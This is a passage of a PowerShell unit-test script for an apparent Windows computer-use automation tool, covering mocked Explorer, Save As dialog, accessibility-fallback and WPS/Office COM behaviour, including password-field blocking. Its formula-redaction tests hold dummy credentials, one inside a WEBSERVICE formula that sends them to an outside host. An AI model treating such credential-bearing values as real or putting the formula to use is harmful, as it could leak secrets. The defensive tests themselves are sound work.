$selPat.Selected = [I6Fix.AutomationElement[]]@((New-Object I6Fix.AutomationElement), (New-Object I6Fix.AutomationElement), (New-Object I6Fix.AutomationElement))
$listEl = New-Object I6Fix.AutomationElement; $listEl.Current.ControlType = [I6Fix.ControlType]::List; $listEl.Patterns['Selection'] = $selPat
$itemEl = New-Object I6Fix.AutomationElement; $itemEl.Current.ControlType = [I6Fix.ControlType]::ListItem; $itemEl.Current.Name = 'a.txt'
$sip = New-Object I6Fix.SelectionItemPattern; $sip.SelectionContainer = $listEl
$itemEl.Patterns['SelectionItem'] = $sip
$editEl = New-Object I6Fix.AutomationElement; $editEl.Current.ControlType = [I6Fix.ControlType]::Edit; $editEl.Current.Name = 'Address'; $editEl.Patterns['Selection'] = $selPat

$baseExp = @{ hwnd = [int64]1100; windowClass = 'CabinetWClass'; procId = [uint32]510; title = 'Docs'; wasVisible = $true; isDialogOrModal = $false; popups = @(); elementMeta = @{ controlType = 'Edit'; name = 'Address'; automationId = '1001'; isPassword = $false } }
# Skipped on Edit / type_text / set_value / scroll
[I6Fix.AutomationElement]::FocusedElement = $editEl
foreach ($act in @('type_text','set_value','scroll','click')) {
  $r = [ordered]@{ action = $act; ok = $true }
  Add-ActionMicroProbe -Baseline $baseExp -Result $r -Hwnd 1100 -Element $editEl
}
Assert-Eq $selPat.GetSelectionCalls 0 'ZERO SelectionPattern walks on Edit/address bar/type_text/set_value/scroll in CabinetWClass'

# Allowed on click/invoke/keypress when ListItem focused
$baseList = @{ hwnd = [int64]1100; windowClass = 'CabinetWClass'; procId = [uint32]510; title = 'Docs'; wasVisible = $true; isDialogOrModal = $false; popups = @(); elementMeta = @{ controlType = 'ListItem'; name = 'a.txt'; automationId = ''; isPassword = $false } }
[I6Fix.AutomationElement]::FocusedElement = $itemEl
$rClick = [ordered]@{ action = 'click'; ok = $true }
Add-ActionMicroProbe -Baseline $baseList -Result $rClick -Hwnd 1100 -Element $itemEl
Assert-Eq $selPat.GetSelectionCalls 1 'SelectionPattern walk runs on click in ListItem'
Assert-True ($rClick['changesSummary'] -match 'selectedCount=3') "Multi-selection surfaced in changesSummary (got '$($rClick['changesSummary'])')"
$res.t12SelectionPatternGate = $true

# ============================================================================
# T12.3: Find-VirtualizedItemsInWindow roots CabinetWClass at GetActiveExplorerTabHwnd + <=6-page ScrollPattern sweep
# ============================================================================
[WindowsComputerUseNative]::Reset()
[I6Fix.AutomationElement]::ByHandle.Clear()
$wCab = New-Object WindowsComputerUseNative+WinRec; $wCab.Hwnd = 1200; $wCab.ClassName = 'CabinetWClass'
[WindowsComputerUseNative]::Wins[1200] = $wCab
[WindowsComputerUseNative]::ActiveExplorerTabs[1200] = 1201

# Top-level CabinetWClass has 200 WinUI3 chrome decoys that would exhaust 160-node BFS
$cabRoot = New-Object I6Fix.AutomationElement; $cabRoot.Current.Name = 'Explorer'
for ($d = 0; $d -lt 200; $d++) { $dec = New-Object I6Fix.AutomationElement; $dec.Current.Name = "ChromeBtn $d"; $cabRoot.AddChild($dec) }
[I6Fix.AutomationElement]::ByHandle[1200] = $cabRoot

# Active ShellTabWindowClass -> UIItemsView with ItemContainerPattern + ScrollPattern
$tabRoot = New-Object I6Fix.AutomationElement; $tabRoot.Current.ClassName = 'ShellTabWindowClass'
$uiItems = New-Object I6Fix.AutomationElement; $uiItems.Current.ClassName = 'UIItemsView'; $uiItems.Current.ControlType = [I6Fix.ControlType]::List
$icPat = New-Object I6Fix.ItemContainerPattern
$spPat = New-Object I6Fix.ScrollPattern; $spPat.Host = $uiItems
# Page 0..2: target 'Q4_Report_Final.pdf' sits on page 2 (so exact FindItemByProperty returns null, ScrollPattern sweep catches substring/stem!)
for ($p = 0; $p -lt 8; $p++) {
  $pg = New-Object 'System.Collections.Generic.List[I6Fix.AutomationElement]'
  $li = New-Object I6Fix.AutomationElement
  $li.Current.ControlType = [I6Fix.ControlType]::ListItem
  $li.Current.Name = if ($p -eq 2) { 'Q4_Report_Final.pdf' } else { "File_$p.txt" }
  $li.RuntimeId = [int[]]@(77, $p + 1)
  $pg.Add($li)
  $spPat.Pages.Add($pg)
}
$uiItems.AddChild($spPat.Pages[0][0])
$uiItems.Patterns['ItemContainer'] = $icPat
$uiItems.Patterns['Scroll'] = $spPat
$tabRoot.AddChild($uiItems)
[I6Fix.AutomationElement]::ByHandle[1201] = $tabRoot

$winObjCab = [ordered]@{ nativeWindowHandle = [int64]1200; className = 'CabinetWClass'; name = 'Work' }
$vSub = @(Find-VirtualizedItemsInWindow -Window $winObjCab -Query 'Report_Final' -MaxResults 1 -TimeoutMs 2000)
Assert-Eq $vSub.Count 1 'CabinetWClass rooted at active tab UIItemsView found substring via ScrollPattern sweep'
Assert-Eq $vSub[0].name 'Q4_Report_Final.pdf' 'Matched item name exact'
Assert-Eq $vSub[0].matchedVia 'scroll_sweep' 'Marked matchedVia=scroll_sweep'
Assert-True ($spPat.ScrollCalls -le 6) "Bounded <=6 scroll pages (actual=$($spPat.ScrollCalls))"

# Stem match ('Q4_Report_Final.docx' -> stem 'Q4_Report_Final' matches 'Q4_Report_Final.pdf') & <=6-page cap on miss
$spPat.ScrollCalls = 0; $spPat.VerticalScrollPercent = 0.0; $uiItems.Children.Clear(); $uiItems.AddChild($spPat.Pages[0][0])
$vStem = @(Find-VirtualizedItemsInWindow -Window $winObjCab -Query 'Q4_Report_Final.docx' -MaxResults 1 -TimeoutMs 2000)
Assert-Eq $vStem.Count 1 'Stem matching finds Q4_Report_Final.pdf when querying Q4_Report_Final.docx'

$spPat.ScrollCalls = 0; $spPat.VerticalScrollPercent = 0.0; $uiItems.Children.Clear(); $uiItems.AddChild($spPat.Pages[0][0])
$vMiss = @(Find-VirtualizedItemsInWindow -Window $winObjCab -Query 'NonExistent_XYZ' -MaxResults 1 -TimeoutMs 2000)
Assert-Eq $vMiss.Count 0 'Missing item returns 0 hits'
Assert-True ($spPat.ScrollCalls -le 6) "Miss sweep strictly bounded to <=6 pages (actual=$($spPat.ScrollCalls))"
$res.t12VirtualizedExplorerSweep = $true

# ============================================================================
# T12.4: Complete-BorrowedInput keeps foreground on Ctrl+Shift+N and New Folder menu clicks
# ============================================================================
[WindowsComputerUseNative]::Reset()
$wExp2 = New-Object WindowsComputerUseNative+WinRec; $wExp2.Hwnd = 1300; $wExp2.Pid = 520; $wExp2.ClassName = 'CabinetWClass'
$wDui = New-Object WindowsComputerUseNative+WinRec; $wDui.Hwnd = 1301; $wDui.Pid = 520; $wDui.ClassName = 'DirectUIHWND'; $wDui.Parent = 1300
$wEditIn = New-Object WindowsComputerUseNative+WinRec; $wEditIn.Hwnd = 1302; $wEditIn.Pid = 520; $wEditIn.ClassName = 'Edit'; $wEditIn.Parent = 1301
$wUser = New-Object WindowsComputerUseNative+WinRec; $wUser.Hwnd = 1399; $wUser.Pid = 999; $wUser.ClassName = 'UserApp'
$wAddrParent = New-Object WindowsComputerUseNative+WinRec; $wAddrParent.Hwnd = 1305; $wAddrParent.Pid = 520; $wAddrParent.ClassName = 'Breadcrumb Parent'; $wAddrParent.Parent = 1300
$wAddrEdit = New-Object WindowsComputerUseNative+WinRec; $wAddrEdit.Hwnd = 1306; $wAddrEdit.Pid = 520; $wAddrEdit.ClassName = 'Edit'; $wAddrEdit.Parent = 1305
foreach ($ww in @($wExp2,$wDui,$wEditIn,$wUser,$wAddrParent,$wAddrEdit)) { [WindowsComputerUseNative]::Wins[$ww.Hwnd] = $ww }
[WindowsComputerUseNative]::Front = 1300
[WindowsComputerUseNative]::FocusedByRoot[1300] = 1302

# Ctrl+Shift+N -> keeps foreground
$stN = @{ target = [int64]1300; user = [int64]1399; procId = [uint32]520; borrowed = $true; keep = $false; drain = $false; popups = @(); probeBaseline = @{ beforeFocusType = 'ListItem'; beforeFocusHwnd = [int64]1301; preRestoreFocusSnapshot = @{ didFocusChange = $true; fType = 'Edit'; fHwnd = [int64]1302; fName = 'New folder'; fAutoId = '' } } }
$resN = [ordered]@{ action = 'keypress'; keys = @('ctrl','shift','n') }
Complete-BorrowedInput -State $stN -Result $resN
Assert-True ($resN['foreground'] -match 'kept in front: Explorer inline') "Ctrl+Shift+N keeps Explorer foreground (got '$($resN['foreground'])')"

# New Folder MenuItem click -> keeps foreground
$stNf = @{ target = [int64]1300; user = [int64]1399; procId = [uint32]520; borrowed = $true; keep = $false; drain = $false; popups = @(); probeBaseline = @{ beforeFocusType = 'MenuItem'; beforeFocusHwnd = [int64]1301; elementMeta = @{ controlType = 'MenuItem'; name = '新建文件夹'; automationId = '' }; preRestoreFocusSnapshot = @{ didFocusChange = $true; fType = 'Edit'; fHwnd = [int64]1302; fName = '新建文件夹'; fAutoId = '' } } }
$resNf = [ordered]@{ action = 'click' }
Complete-BorrowedInput -State $stNf -Result $resNf
Assert-True ($resNf['foreground'] -match 'kept in front: Explorer inline') "New Folder menu click keeps foreground (got '$($resNf['foreground'])')"

# Address bar Edit under Breadcrumb Parent MUST NOT retain foreground even on Ctrl+Shift+N
[WindowsComputerUseNative]::FocusedByRoot[1300] = 1306
$stAddr = @{ target = [int64]1300; user = [int64]1399; procId = [uint32]520; borrowed = $true; keep = $false; drain = $false; popups = @(); probeBaseline = @{ beforeFocusType = 'ListItem'; beforeFocusHwnd = [int64]1301; preRestoreFocusSnapshot = @{ didFocusChange = $true; fType = 'Edit'; fHwnd = [int64]1306; fName = ''; fAutoId = '' } } }
$resAddr = [ordered]@{ action = 'keypress'; keys = @('ctrl','shift','n') }
Complete-BorrowedInput -State $stAddr -Result $resAddr
Assert-True ($resAddr['foreground'] -notmatch 'Explorer inline') 'Breadcrumb Parent Edit MUST NOT keep Explorer foreground'
$res.t12ExplorerInlineEditRetention = $true

# ============================================================================
# T12.5 & H04.1: Breadcrumb reconstruction + <40ms LocationURL fallback + Localized Known Folders
# ============================================================================
$kfOv = @{
  Desktop   = 'C:\Users\Alice\Desktop'
  Downloads = 'D:\Downloads'
  Documents = 'C:\Users\Alice\Documents'
  Pictures  = 'C:\Users\Alice\Pictures'
  Music     = 'C:\Users\Alice\Music'
  Videos    = 'C:\Users\Alice\Videos'
  OneDrive  = 'C:\Users\Alice\OneDrive'
}
foreach ($pair in @(
  @('Desktop','C:\Users\Alice\Desktop'), @('桌面','C:\Users\Alice\Desktop'),
  @('Downloads','D:\Downloads'), @('地址: 下载','D:\Downloads'),
  @('Documents','C:\Users\Alice\Documents'), @('文档\Reports','C:\Users\Alice\Documents\Reports'),
  @('Pictures','C:\Users\Alice\Pictures'), @('图片','C:\Users\Alice\Pictures'),
  @('Music','C:\Users\Alice\Music'), @('音乐','C:\Users\Alice\Music'),
  @('Videos','C:\Users\Alice\Videos'), @('视频','C:\Users\Alice\Videos'),
  @('OneDrive - Personal','C:\Users\Alice\OneDrive')
)) {
  Assert-Eq (Resolve-LocalizedKnownFolderPath -Label $pair[0] -KnownFolderOverrides $kfOv) $pair[1] "KnownFolder '$($pair[0])'"
}

# Win11 XAML breadcrumb segment buttons
$bcTree = @{
  controlType = 'Window'; name = 'Demo - File Explorer'
  children = @(
    @{
      controlType = 'List'; automationId = 'BreadcrumbBar'; name = 'Breadcrumb'
      children = @(
        @{ controlType = 'Button'; name = 'This PC' },
        @{ controlType = 'Button'; name = 'Local Disk (D:)' },
        @{ controlType = 'Button'; name = 'Projects' },
        @{ controlType = 'Button'; name = 'Demo' }
      )
    }
  )
}
$ctxBc = Get-ExplorerLightweightContext -TreeNode $bcTree -Window @{ nativeWindowHandle = 1400; className = 'CabinetWClass'; name = 'Demo - File Explorer' } -KnownFolderOverrides $kfOv
Assert-Eq $ctxBc.folderPath 'D:\Projects\Demo' 'Win11 XAML breadcrumb buttons reconstruct D:\Projects\Demo'

# ZH Known Folder breadcrumb
$bcTreeZh = @{
  controlType = 'Window'; name = 'Sub - 文件资源管理器'
  children = @(
    @{
      controlType = 'ToolBar'; automationId = 'PART_BreadcrumbBar'; name = '地址'
      children = @(
        @{ controlType = 'Button'; name = '此电脑' },
        @{ controlType = 'Button'; name = '下载' },
        @{ controlType = 'Button'; name = 'Sub' }
      )
    }
  )
}
$ctxBcZh = Get-ExplorerLightweightContext -TreeNode $bcTreeZh -KnownFolderOverrides $kfOv
Assert-Eq $ctxBcZh.folderPath 'D:\Downloads\Sub' 'ZH breadcrumb reconstructs Downloads\Sub'

# Bounded active-tab LocationURL fallback when Address & breadcrumbs are absent
$ctxUrl = Get-ExplorerLightweightContext -TreeNode @{ controlType = 'Window'; name = 'My Work' } -Window @{ nativeWindowHandle = 1401; className = 'CabinetWClass'; name = 'My Work' } -LocationUrlFallback { param($h) return 'file:///C:/Users/Alice/My%20Work' }
Assert-Eq $ctxUrl.folderPath 'C:\Users\Alice\My Work' 'Active-tab LocationURL decodes file:/// URL cleanly'
$res.t12AndH04KnownFoldersAndBreadcrumbs = $true

# ============================================================================
# H04.2 & H04.3: inspect_native_dialog (<15ms, 0 Convert-Tree) + bridge_fill_and_confirm + Auto-Suggest + confirm_overwrite
# ============================================================================
[WindowsComputerUseNative]::Reset()
[I6Fix.AutomationElement]::ByHandle.Clear()
$script:ConvertTreeCalls = 0

$wDlg = New-Object WindowsComputerUseNative+WinRec; $wDlg.Hwnd = 4000; $wDlg.Pid = 800; $wDlg.Title = '另存为'; $wDlg.ClassName = '#32770'
$wAddrTb = New-Object WindowsComputerUseNative+WinRec; $wAddrTb.Hwnd = 4001; $wAddrTb.Pid = 800; $wAddrTb.Title = '地址: 下载'; $wAddrTb.ClassName = 'ToolbarWindow32'; $wAddrTb.Parent = 4000
$wEdit = New-Object WindowsComputerUseNative+WinRec; $wEdit.Hwnd = 4002; $wEdit.Pid = 800; $wEdit.ClassName = 'Edit'; $wEdit.Parent = 4000; $wEdit.CtrlId = 1001
$wOk = New-Object WindowsComputerUseNative+WinRec; $wOk.Hwnd = 4003; $wOk.Pid = 800; $wOk.Title = '保存(&S)'; $wOk.ClassName = 'Button'; $wOk.Parent = 4000; $wOk.CtrlId = 1; $wOk.CloseOnBmClick = $true
foreach ($ww in @($wDlg,$wAddrTb,$wEdit,$wOk)) { [WindowsComputerUseNative]::Wins[$ww.Hwnd] = $ww }
$d4000 = New-Object WindowsComputerUseNative+DialogInspection; $d4000.Kind = 'file_save'; $d4000.FileNameEditHwnd = 4002; $d4000.ConfirmButtonHwnd = 4003; $d4000.AddressToolbarHwnd = 4001
[WindowsComputerUseNative]::Dialogs[4000] = $d4000

$elEdit4 = New-Object I6Fix.AutomationElement; $elEdit4.Current.ControlType = [I6Fix.ControlType]::Edit; $elEdit4.Current.Name = '文件名'; $elEdit4.Current.NativeWindowHandle = 4002; $elEdit4.RuntimeId = [int[]]@(40,2)
$elOk4 = New-Object I6Fix.AutomationElement; $elOk4.Current.ControlType = [I6Fix.ControlType]::Button; $elOk4.Current.Name = '保存'; $elOk4.Current.NativeWindowHandle = 4003; $elOk4.RuntimeId = [int[]]@(40,3)
[I6Fix.AutomationElement]::ByHandle[4002] = $elEdit4
[I6Fix.AutomationElement]::ByHandle[4003] = $elOk4

$inspRes = Invoke-InspectNativeDialog -InputObject ([pscustomobject]@{ nativeWindowHandle = 4000 }) -KnownFolderOverrides $kfOv
Assert-True ($inspRes.ok -and $inspRes.isNativeDialog) 'inspect_native_dialog succeeds'
Assert-Eq $script:ConvertTreeCalls 0 'inspect_native_dialog performs ZERO Convert-Tree traversal'
Assert-Eq $inspRes.nativeDialog.currentDirectory 'D:\Downloads' 'Localized ZH Toolbar resolves to D:\Downloads'
Assert-Eq $inspRes.nativeDialog.controls.fileNameInput.nativeWindowHandle 4002 'fileNameInput resolved'
Assert-Eq $inspRes.nativeDialog.controls.confirmButton.nativeWindowHandle 4003 'confirmButton resolved'

# bridge_fill_and_confirm: normal close + Auto-Suggest dismissal + fileNameInput focus
[WindowsComputerUseNative]::MockAutoSuggestVisibleCount = 1
$bfRes = Invoke-BridgeFillAndConfirm -InputObject ([pscustomobject]@{ nativeWindowHandle = 4000; path = 'D:\Downloads\out.txt' }) -KnownFolderOverrides $kfOv
Assert-True $bfRes.ok 'bridge_fill_and_confirm succeeds'
Assert-Eq $bfRes.editMethod 'EM_REPLACESEL' 'Uses Set-NativeEditText EM_REPLACESEL'
Assert-True $bfRes.readbackVerified 'Readback verified'
Assert-True $bfRes.autoSuggestDismissed 'Visible Auto-Suggest Dropdown dismissed before IDOK'
Assert-True $bfRes.fileNameFocused 'fileNameInput focused via WM_NEXTDLGCTL before IDOK'
Assert-Eq $bfRes.confirmMethod 'BM_CLICK' 'Confirmed via Invoke-NativeButton BM_CLICK'
Assert-True $bfRes.dialogClosed 'Reported dialogClosed=true'
Assert-True (-not $bfRes.confirmOverwriteDetected) 'No overwrite dialog on clean save'

# Readback mismatch MUST fail closed without clicking confirmButton
$wDlg.Visible = $true; $wEdit.ReadbackMutateMismatch = $true
$bmBeforeMismatch = [WindowsComputerUseNative]::BmClickCalls
Assert-Throws { Invoke-BridgeFillAndConfirm -InputObject ([pscustomobject]@{ nativeWindowHandle = 4000; path = 'D:\Downloads\out.txt' }) -KnownFolderOverrides $kfOv } 'WCU_BRIDGE_READBACK_MISMATCH' 'Readback mismatch throws fail-closed error'
Assert-Eq ([WindowsComputerUseNative]::BmClickCalls) $bmBeforeMismatch 'ZERO BM_CLICK calls when readback fails'

# Post-click confirm_overwrite modal detection
$wEdit.ReadbackMutateMismatch = $false; $wOk.CloseOnBmClick = $false; $wOk.SpawnOverwriteHwndOnBmClick = 4100
$wOw = New-Object WindowsComputerUseNative+WinRec; $wOw.Hwnd = 4100; $wOw.Pid = 800; $wOw.Title = '确认另存为'; $wOw.ClassName = '#32770'; $wOw.Owner = 4000; $wOw.Visible = $false
$wOwYes = New-Object WindowsComputerUseNative+WinRec; $wOwYes.Hwnd = 4101; $wOwYes.Pid = 800; $wOwYes.Title = '是(&Y)'; $wOwYes.ClassName = 'Button'; $wOwYes.Parent = 4100; $wOwYes.CtrlId = 6
[WindowsComputerUseNative]::Wins[4100] = $wOw; [WindowsComputerUseNative]::Wins[4101] = $wOwYes
$d4100 = New-Object WindowsComputerUseNative+DialogInspection; $d4100.Kind = 'confirm_overwrite'; $d4100.OwnerHwnd = 4000; $d4100.YesButtonHwnd = 4101
[WindowsComputerUseNative]::Dialogs[4100] = $d4100
$elYes = New-Object I6Fix.AutomationElement; $elYes.Current.ControlType = [I6Fix.ControlType]::Button; $elYes.Current.Name = '是(Y)'; $elYes.Current.NativeWindowHandle = 4101; $elYes.RuntimeId = [int[]]@(41,1)
[I6Fix.AutomationElement]::ByHandle[4101] = $elYes

$bfOw = Invoke-BridgeFillAndConfirm -InputObject ([pscustomobject]@{ nativeWindowHandle = 4000; path = 'D:\Downloads\exists.txt'; overwriteWaitMs = 150 }) -KnownFolderOverrides $kfOv
Assert-True $bfOw.confirmOverwriteDetected 'Detects post-click confirm_overwrite modal'
Assert-Eq $bfOw.overwriteDialog.hwnd 4100 'Reports overwrite dialog HWND=4100'
Assert-Eq $bfOw.overwriteDialog.kind 'confirm_overwrite' 'Reports confirm_overwrite kind'
Assert-Eq $bfOw.overwriteDialog.controls.yesButton.nativeWindowHandle 4101 'Reports overwrite yesButton control'
$res.h04DialogFastPathAndBridge = $true

# ============================================================================
# H01: Test-WindowResponsive & Assert-NativeInputTarget confirmation retry
# ============================================================================
[WindowsComputerUseNative]::Reset()
$wSet = New-Object WindowsComputerUseNative+WinRec; $wSet.Hwnd = 5000; $wSet.Pid = 900; $wSet.ClassName = 'ApplicationFrameWindow'; $wSet.Title = 'Settings'
[WindowsComputerUseNative]::Wins[5000] = $wSet
$qTrans = New-Object 'System.Collections.Generic.Queue[string]'
$qTrans.Enqueue('hung'); $qTrans.Enqueue('responsive')
[WindowsComputerUseNative]::ProbeStatuses[5000] = $qTrans
Assert-True (Test-WindowResponsive -Hwnd 5000) 'Transient hung (!IsHungAppWindow) recovers via 1500ms confirmation probe'
Assert-Eq ([WindowsComputerUseNative]::ProbeTimeouts.Count) 2 'Ran exactly 2 probes (500u then 1500u)'
Assert-Eq ([WindowsComputerUseNative]::ProbeTimeouts[0]) 500 'First probe 500ms'
Assert-Eq ([WindowsComputerUseNative]::ProbeTimeouts[1]) 1500 'Confirmation probe 1500ms'

# Truly hung window fails closed with WCU_TARGET_UNRESPONSIVE without retry
[WindowsComputerUseNative]::ProbeTimeouts.Clear()
$qTrueHung = New-Object 'System.Collections.Generic.Queue[string]'
$qTrueHung.Enqueue('hung')
[WindowsComputerUseNative]::ProbeStatuses[5000] = $qTrueHung
[void][WindowsComputerUseNative]::HungWindows.Add(5000)
Assert-Throws { Assert-NativeInputTarget 5000 } 'WCU_TARGET_UNRESPONSIVE' 'Truly hung window throws WCU_TARGET_UNRESPONSIVE'
Assert-Eq ([WindowsComputerUseNative]::ProbeTimeouts.Count) 1 'Truly hung skips 1500ms confirmation retry'
$res.h01ResponsiveRetry = $true

# ============================================================================
# LegacyIAccessible PS fallback (read ONLY when blank, invoke ONLY when NotSupported; password blocked)
# ============================================================================
[WindowsComputerUseNative]::Reset()
$wLeg = New-Object WindowsComputerUseNative+WinRec; $wLeg.Hwnd = 6001; $wLeg.Pid = 910; $wLeg.ClassName = 'Qt5QWindow'
[WindowsComputerUseNative]::Wins[6001] = $wLeg
$legInf = New-Object WindowsComputerUseNative+LegacyAccessibleInfo; $legInf.Name = 'Legacy Name'; $legInf.Value = 'Legacy Value'; $legInf.DefaultAction = 'Click'
[WindowsComputerUseNative]::LegacyAcc[6001] = $legInf
[void][WindowsComputerUseNative]::LegacyInvokeAllow.Add(6001)

# Non-blank UIA Name + Value -> ZERO LegacyIAccessible calls
$elFull = New-Object I6Fix.AutomationElement; $elFull.Current.Name = 'UIA Name'; $elFull.Current.NativeWindowHandle = 6001; $elFull.RuntimeId = [int[]]@(60,1)
$vpFull = New-Object I6Fix.ValuePattern; $vpFull.Value = 'UIA Value'; $elFull.Patterns['Value'] = $vpFull
$infoFull = Convert-ElementInfo -Element $elFull -DetailLevel 'full' -UseCache
Assert-Eq $infoFull.name 'UIA Name' 'Keeps UIA Name'
Assert-Eq $infoFull.value 'UIA Value' 'Keeps UIA Value'
Assert-Eq ([WindowsComputerUseNative]::LegacyReadCalls) 0 'ZERO LegacyIAccessible calls when UIA Name & Value are populated'

# Blank UIA Name/Value -> LegacyIAccessible fills them
$elBlank = New-Object I6Fix.AutomationElement; $elBlank.Current.Name = ''; $elBlank.Current.NativeWindowHandle = 6001; $elBlank.RuntimeId = [int[]]@(60,2)
$infoBlank = Convert-ElementInfo -Element $elBlank -DetailLevel 'full' -UseCache
Assert-Eq $infoBlank.name 'Legacy Name' 'LegacyIAccessible fills blank Name'
Assert-Eq $infoBlank.value 'Legacy Value' 'LegacyIAccessible fills blank Value'
Assert-True $infoBlank.legacyAccessibleFallback 'Marked legacyAccessibleFallback=true'

# Password element -> NEVER calls LegacyIAccessible
[WindowsComputerUseNative]::LegacyReadCalls = 0
$elPwd = New-Object I6Fix.AutomationElement; $elPwd.Current.Name = ''; $elPwd.Current.IsPassword = $true; $elPwd.Current.NativeWindowHandle = 6001; $elPwd.RuntimeId = [int[]]@(60,3)
$infoPwd = Convert-ElementInfo -Element $elPwd -DetailLevel 'full' -UseCache
Assert-Eq ([WindowsComputerUseNative]::LegacyReadCalls) 0 'ZERO LegacyIAccessible calls on password control'

# InvokePattern throws NotSupported -> falls back to TryInvokeLegacyDefaultAction
$invPat = New-Object I6Fix.InvokePattern; $invPat.ThrowNotSupported = $true
$elInv = New-Object I6Fix.AutomationElement; $elInv.Current.ControlType = [I6Fix.ControlType]::Button; $elInv.Current.NativeWindowHandle = 6001
$elInv.Patterns['Invoke'] = $invPat
$invMethod = Invoke-UiaPattern -Element $elInv -Hwnd 6001
Assert-Eq $invMethod 'LegacyIAccessible.DoDefaultAction' 'InvokePattern NotSupported falls back to LegacyIAccessible.DoDefaultAction'

# Password control blocked from LegacyIAccessible invoke
[WindowsComputerUseNative]::LegacyInvokeCalls = 0
$elInvPwd = New-Object I6Fix.AutomationElement; $elInvPwd.Current.ControlType = [I6Fix.ControlType]::Button; $elInvPwd.Current.IsPassword = $true; $elInvPwd.Current.NativeWindowHandle = 6001
$elInvPwd.Patterns['Invoke'] = $invPat
$invPwdMethod = Invoke-UiaPattern -Element $elInvPwd -Hwnd 6001
Assert-Eq $invPwdMethod $null 'Password control never invokes LegacyIAccessible'
Assert-Eq ([WindowsComputerUseNative]::LegacyInvokeCalls) 0 'ZERO LegacyIAccessible invoke calls on password control'
$res.legacyAccessibleFallback = $true

# ============================================================================
# WPS & Office COM Expansion (KET / KWPS / KWPP + sheetNames(20) + redacted formula + headings(30) + slideTitles(40))
# ============================================================================
[WindowsComputerUseNative]::Reset()
foreach ($oh in @(7001,7002,7003)) {
  $wo = New-Object WindowsComputerUseNative+WinRec; $wo.Hwnd = $oh; $wo.Pid = 920
  [WindowsComputerUseNative]::Wins[$oh] = $wo
}
$relOrder = New-Object System.Collections.Generic.List[string]
$relFn = { param($o) if ($null -ne $o -and $o.PSObject.Properties['_tag']) { $relOrder.Add([string]$o._tag) } }

# Formula redaction checks
Assert-Eq (Format-RedactedExcelFormula '=SUM(A1:A10)') '=SUM(A1:A10)' 'Safe Excel formula preserved verbatim'
$redF = Format-RedactedExcelFormula '=CONCAT("api_key=sk-1234567890abcdef", "https://alice:s3cret@host/db")'
Assert-True ($redF -notmatch 'sk-1234567890abcdef' -and $redF -notmatch 's3cret' -and $redF -match '\[REDACTED\]') "Sensitive formula tokens redacted (got '$redF')"

# WPS Spreadsheets (KET.Application): 25 sheets -> cap 20 + redacted formula + reverse release
$mockSheets = [pscustomobject]@{ _tag = 'ket_sheets'; Count = 25 }
$mockSheets | Add-Member ScriptMethod Item { param($i) return [pscustomobject]@{ _tag = "sh_$i"; Name = "Sheet_$i" } }
$mockAc = [pscustomobject]@{ _tag = 'ket_ac'; Formula = '=WEBSERVICE("https://user:pass123@api.test/v1")' }
$mockKetUsed = [pscustomobject]@{ _tag = 'ket_used'; Rows = [pscustomobject]@{ _tag = 'kr'; Count = 1 }; Columns = [pscustomobject]@{ _tag = 'kc'; Count = 1 }; Value2 = '42' }
$mockKetUsed | Add-Member ScriptMethod Address { param($a,$b) return 'A1' }
$mockKetApp = [pscustomobject]@{
  _tag = 'ket_app'; Hwnd = [int64]7001
  ActiveWorkbook = [pscustomobject]@{ _tag = 'ket_wb'; Name = 'Plan.et'; Worksheets = $mockSheets }
  ActiveSheet = [pscustomobject]@{ _tag = 'ket_ws'; Name = 'Sheet_1'; UsedRange = $mockKetUsed }
  ActiveCell = $mockAc
  Selection = $null
}
$seenProgId = ''
$ketEx = Get-OfficeComStructuredExcerpt -TargetHwnd 7001 -WindowClass 'ETMainFrame' -ComResolver { param($p) $script:seenProgId = $p; return $mockKetApp } -ComReleaser $relFn
Assert-Eq $script:seenProgId 'KET.Application' 'WPS Spreadsheets resolves KET.Application'
Assert-Eq $ketEx.source 'wps_com' 'WPS source == wps_com'
Assert-Eq $ketEx.sheetNames.Count 20 'sheetNames capped at 20'
Assert-Eq $ketEx.sheetNames[0] 'Sheet_1' 'First sheet name exact'
Assert-True ($ketEx.formula -notmatch 'pass123' -and $ketEx.formula -match '\[REDACTED\]') 'Active cell formula redacted'
Assert-Eq $relOrder[$relOrder.Count - 1] 'ket_app' 'Reverse COM release frees KET Application last'

# WPS Writer (KWPS.Application): 35 headings -> cap 30 + skips body paragraphs
$mockDocParas = [pscustomobject]@{ _tag = 'kwps_paras'; Count = 40 }
$mockDocParas | Add-Member ScriptMethod Item {
  param($i)
  if ($i -le 35) {
    return [pscustomobject]@{ _tag = "p_$i"; OutlineLevel = 1; Range = [pscustomobject]@{ _tag = "r_$i"; Text = ("Heading $i" + [char]13) } }
  }
  return [pscustomobject]@{ _tag = "p_$i"; OutlineLevel = 10; Range = [pscustomobject]@{ _tag = "r_$i"; Text = ("Body text $i" + [char]13) } }
}
$mockKwpsDoc = [pscustomobject]@{ _tag = 'kwps_doc'; Name = 'Spec.wps'; Paragraphs = $mockDocParas }
$mockKwpsDoc | Add-Member ScriptMethod ComputeStatistics { param($k) return 100 }
$mockKwpsSel = [pscustomobject]@{ _tag = 'kwps_sel'; Text = 'intro' }
$mockKwpsSel | Add-Member ScriptMethod Information { param($k) return 2 }
$mockKwpsApp = [pscustomobject]@{ _tag = 'kwps_app'; Hwnd = [int64]7002; ActiveDocument = $mockKwpsDoc; Selection = $mockKwpsSel }
$kwpsEx = Get-OfficeComStructuredExcerpt -TargetHwnd 7002 -WindowClass 'WpsMainFrame' -ComResolver { param($p) $script:seenProgId = $p; return $mockKwpsApp }
Assert-Eq $script:seenProgId 'KWPS.Application' 'WPS Writer resolves KWPS.Application'
Assert-Eq $kwpsEx.headings.Count 30 'Word/WPS headings capped at top-30'
Assert-Eq $kwpsEx.headings[0] 'Heading 1' 'First heading exact'
Assert-Eq $kwpsEx.headings[29] 'Heading 30' '30th heading exact'

# WPS Presentation (KWPP.Application): 45 slides -> cap 40 slideTitles + RPC_E_CALL_REJECTED busy check
$mockSlidesCol = [pscustomobject]@{ _tag = 'kwpp_slides'; Count = 45 }
$mockSlidesCol | Add-Member ScriptMethod Item {
  param($i)
  $tSh = [pscustomobject]@{ _tag = "ts_$i"; TextFrame = [pscustomobject]@{ _tag = "tf_$i"; TextRange = [pscustomobject]@{ _tag = "tr_$i"; Text = "Slide Title $i" } } }
  return [pscustomobject]@{ _tag = "sl_$i"; Shapes = [pscustomobject]@{ _tag = "shs_$i"; HasTitle = -1; Title = $tSh; Count = 1 } }
}
$mockKwppApp = [pscustomobject]@{
  _tag = 'kwpp_app'; HWND = [int64]7003
